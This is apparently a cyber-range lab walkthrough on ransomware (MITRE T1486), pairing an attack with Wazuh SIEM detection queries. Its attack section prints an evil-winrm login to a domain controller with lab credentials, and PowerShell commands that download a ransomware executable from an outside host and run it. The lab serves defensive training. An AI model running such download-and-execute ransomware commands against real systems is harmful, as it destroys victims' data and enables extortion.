## **INTRODUCTION**

In this scenario, we will cover how to exploit and detect: Data Encrypted for Impact [T1486]. The scenario is laid out in a format where you shall do the attacks and look for the logs in the SIEM.

> Adversaries may encrypt data on target systems or on large numbers of systems in a network to interrupt availability to system and network resources. They can attempt to render stored data inaccessible by encrypting files or data on local and remote drives and withholding access to a decryption key. This may be done in order to extract monetary compensation from a victim in exchange for decryption or a decryption key (ransomware) or to render data permanently inaccessible in cases where the key is not saved or transmitted
> 
> Source_:_[_https://attack.mitre.org/techniques/T1486/_](https://attack.mitre.org/techniques/T1190/)

## **LAB ACCESS GUIDELINES**

To support completion of this scenario, you are provided with a Kali VM that can be used for receiving reverse connections.

Browser based access is provided via the web service for GUI and ssh service for webshell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.10.115|rangeadmin|password_CR!|
|Wazuh/ELK|192.168.125.50|||

For VPN access steps, see the Rules section.

## **Accessing the SIEM (Security Event Logs)**

In this scenario, we shall be using Wazuh as a Security Information and Event Management (SIEM) utility and focusing on the Windows Event logs primarily to detect the attacks laid out from the Security Events logs.

Open the Kibana Service on the SIEM and click on the menu icon as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f5fe2aaf_wazuh01.png)

Click on Wazuh as shown below:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/6eefdb2f_wazuh02.png)

Once the dashboard loads, click on the arrow as shown below to display the Wazuh modules:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/4e5bf2a5_wazuh03.png)

Click on Security Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/fa203176_wazuh04.png)

On the Security Events dashboard, click on Events:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/add1f4b6_wazuh05.png)

We should be able to access the Event logs for our detection phase of each attack.

![](https://cdn.cyberranges.com/public/user/67616ab1a3907f65136f4525/a24a8038_events.png)

Since we shall be doing the attacks and looking for the logs immediately after execution, we can reduce the period to 15 minutes to lessen the number of logs. Click on the time range:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/851cea3c_wazuh07.png)

Change the period to 15 Minutes and click on Update:

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/f8aec6cc_wazuh08.png)

We are now ready to proceed with the attacks.

### Attack

Access the Kali Machine via RDP, open the terminal, and type the following command to connect to the WinRM port of the target (DC01):

```
evil-winrm -i 192.168.125.25 -u rangeadmin -p 'password_CR1'
```

![](https://cdn.cyberranges.com/public/user/6686b1ce1db171001b2dfa0f/01eb4ad8_1.png)

Once we have PowerShell access on the target, we shall use the Powershell **wget** module to download and execute our ransomware from the watering hole server.

The command for that is:

```
wget http://sshowmethemoney.com/tesla.exe -OutFile .\Tesla.exe
ls
./Tesla.exe
```

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/a4f1b8b5_tesladownload.png)

We can see it successfully runs with no errors.

From there, if we go back to our Target machine and login via RDP, we are met with this note:

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/106612ce_ransomware.png)

### Detection

As the above attack uses the PowerShell Module to check the processes running on the workstation, we can look for "Module logging" for Windows PowerShell events. On the Security Events dashboard, we can filter for **Windows Event ID 4103** ("Module logging" for Windows PowerShell) on DC01. Ensure that **data.win.eventdata.payload** field is toggled.

```
agent.name: "dc01" and data.win.system.eventID: "4103"
```

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/4cb48c32_powershelllogin.png)

From here we are able to retrieve all the commands that we run inside PowerShell

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/8329dd64_sshowme.png)

At around the same time we can use the Integrity Monitoring Module where we observe a file by name "Tesla.exe" being added to the Documents Folder.

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/98735285_fim.png)

And at around the same time investigation all new process creations, we will be able to see a new process for tesla.exe being created under the description as '**calc'** this can be achieved by filtering by the filter below in wazuh:

```
data.win.system.eventID: "1" 
```

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/7ac2c0dc_process.png)

The file encryption process starts almost immediately, and we will see files being deleted as encrypted files are created, the encrypted format is **.ecc.**

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/9ddec985_ecrypted.png)

and on our desktop these files are created:

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/a78de56a_encrypted.png)

Opening the **help_to_decrypt_your_files.txt** reads:

![](https://cdn.cyberranges.com/public/user/6773de22a3907f65136f594c/9ea9a46b_note.png)

## **CONCLUSION**

This concludes this scenario, which examines how attackers perform some Data Encrypted for Impact Techniques and how one can detect them.